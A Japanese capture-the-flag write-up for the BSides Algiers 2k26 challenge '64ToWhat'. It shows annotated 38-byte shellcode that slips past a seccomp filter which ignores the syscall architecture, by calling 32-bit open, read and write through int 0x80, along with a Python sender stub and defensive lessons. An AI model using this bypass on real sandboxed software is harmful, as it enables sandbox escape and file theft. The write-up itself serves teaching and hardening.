---
title: "int 0x80 で seccomp を回避｜BSides Algiers 2k26 64ToWhat writeup"
slug: bsides-2k26-64-to-what
date: 2026-12-19
kind: writeup
field: security
summary: "seccomp で open・read・execve を禁じた上で 40 バイトの機械語を実行させる問題。規則が arch を見ていないので、int 0x80 で 32 ビットの open・read・write を呼ぶ 38 バイトの機械語でフラグを読んだ記録。"
comment: "seccomp の規則が arch を見てないだけで、64 ビットの禁止が丸ごと素通りになる。こういう一行の見落としが一番効くんだよな。"
draft: true
status: "⏳ 2027/01/19 公開予定"
queue: 34
---

BSides Algiers 2k26 CTF の pwn の問題「64ToWhat」の writeup。seccomp の規則がシステムコールの番号しか見ていないので、32 ビットの入口 `int 0x80` から素通りできる。

> One shellcode to rule them all.
>
> The flag is in `flag.txt`.

- 接続先: 大会のページで「Start Instance」を押すと `ncat --ssl-verify <ホスト> 443` が出る（チームごとのサーバー、30 分で切れる）
- 配布物: `chall`（x86-64 ELF）・`main.c`
- タグ: retf, shellcode, pwn, seccomp
- フラグ: `shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}`

## 最初に見たもの

```c
#define CODE    0x40404000
#define SC_SIZE 0x28

int main(void) {
    ...
    unsigned char *code = mmap((void *)CODE, PAGE, PROT_READ | PROT_WRITE | PROT_EXEC,
                               MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    printf("Shellcode: ");
    if (read(0, code, SC_SIZE) <= 0) exit(1);     // 40 バイトまで

    sandbox();                                     // seccomp を掛ける
    ((void (*)(void))code)();                      // 飛ぶ
```

- 番地 `0x40404000` に、読み書き実行できるページを作る（**32 ビットに収まる番地**）。
- 機械語は最大 **40 バイト**。
- 飛ぶ前に seccomp（システムコールの制限）を掛ける。

seccomp の規則は「この番号は殺す、残りは許す」の形。

```c
BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, nr)),   // 番号だけ読む
BPF_JUMP(BPF_JMP | BPF_JGE | BPF_K, 0x40000000, 0, 1),   /* no x32 ABI */
BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
DENY(0),    /* read    */
DENY(2),    /* open    */
DENY(257),  /* openat  */
DENY(59),   /* execve  */
...          // pread64, readv, recvfrom, openat2, fork, clone, ptrace, io_uring なども
BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ALLOW),
```

64 ビットの「開く」「読む」「実行する」系は全部ふさがれている。`write`（1）は許されている。

## 穴

規則が見ているのは `seccomp_data.nr`（システムコールの番号）だけで、**`seccomp_data.arch`（どの呼び出し方か）を見ていない**。

x86-64 の Linux には呼び出しの入口が複数ある。

| 入口 | 使われる表 | open | read | write |
|---|---|---|---|---|
| `syscall` | 64 ビット | 2 | 0 | 1 |
| `int 0x80` | 32 ビット（i386） | 5 | 3 | 4 |

`int 0x80` で 5 番を呼ぶと、カーネルは 32 ビットの `open` を実行する。しかし規則から見ると「5 番」は 64 ビットの `fstat` の番号で、拒否の一覧に無い。同じく 3（64 ビットの `close`）、4（`stat`）も通る。

x32 の番号（`0x40000000` 以上）は丁寧にふさいであるのに、i386 の入口が残っていた。

## 攻め方

### 32 ビットの呼び出しの決まり

`int 0x80` では、番号を `eax`、引数を `ebx`・`ecx`・`edx` に入れる。引数は 32 ビットに切り詰められるので、ポインターは 4GB 以下の番地でないと渡せない。ページが `0x40404000` に置かれているのは、このため。

### `retf` は要らなかった

タグとフラグ（`retf to 0x23`）が示す想定解は、`retf` でコードセグメントを `0x23` に切り替えて 32 ビットのモードに入ってから `int 0x80` を打つ、というもの。

ただ、64 ビットのモードのまま `int 0x80` を打っても、同じ 32 ビットの入口に入る。切り替えの命令が要らないぶん短くなるので、こちらにした。

### 機械語（38 バイト）

```
bb 1e 40 40 40      mov  ebx, 0x4040401e    ; "flag.txt" の番地（機械語の末尾）
31 c9               xor  ecx, ecx           ; O_RDONLY
6a 05 58            push 5 ; pop rax        ; i386 の open
cd 80               int  0x80               ; eax = fd

93                  xchg eax, ebx           ; ebx = fd, eax = パスの番地
91                  xchg eax, ecx           ; ecx = パスの番地（読み込み先に使い回す）, eax = 0
6a 7f 5a            push 0x7f ; pop rdx     ; 127 バイト
b0 03               mov  al, 3              ; i386 の read
cd 80               int  0x80               ; eax = 読めた長さ

92                  xchg eax, edx           ; edx = 長さ
6a 04 58            push 4 ; pop rax        ; i386 の write
6a 01 5b            push 1 ; pop rbx        ; 標準出力
cd 80               int  0x80

66 6c 61 67 2e 74 78 74      "flag.txt"
```

40 バイトに収めるための工夫。

- `push 数; pop レジスター` は 3 バイト。`mov eax, 5`（5 バイト）より短い。
- `xchg eax, レジスター` は 1 バイト。戻り値の受け渡しに使う。
- 読み込み先の領域を別に用意せず、パスの文字列の置き場に上書きする。
- 文字列の終端の 0 は、`mmap` したページが 0 で埋まっているのを使う。

送ったあと、フラグを出力して（その先は壊れた命令を踏んで）落ちる。出力は済んでいるので構わない。

### 送る

接続は TLS。

```python
ctx = ssl.create_default_context()
s = ctx.wrap_socket(socket.create_connection((host, 443), timeout=15), server_hostname=host)
# "Shellcode: " を待って 40 バイト送り、返ってきたものを表示
```

## 実行結果

```
shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}
```

## つまずいた点

Apple Silicon の Mac では、amd64 のエミュレーション（Docker）の下で seccomp の設定が失敗し、`int 0x80` も動かなかった。手元では確かめられず、本番に 1 回送って通った。こういう「カーネルの細かい動き」に乗る問題は、エミュレーションでは再現できないことがある。

## 学び

- seccomp の規則は、まず `arch` を確かめるのが定石。番号だけを見ると、別の入口（i386、x32）から同じ番号で別の処理を呼べてしまう。
- 「拒否の一覧」型の規則は、漏れを 1 つ見つければ破れる。「許可の一覧」型のほうが堅い。
- 予備として、`open` だけ `int 0x80`、出力は 64 ビットの `sendfile`（40 番、拒否されていない）にした 36 バイトの版も用意していた。
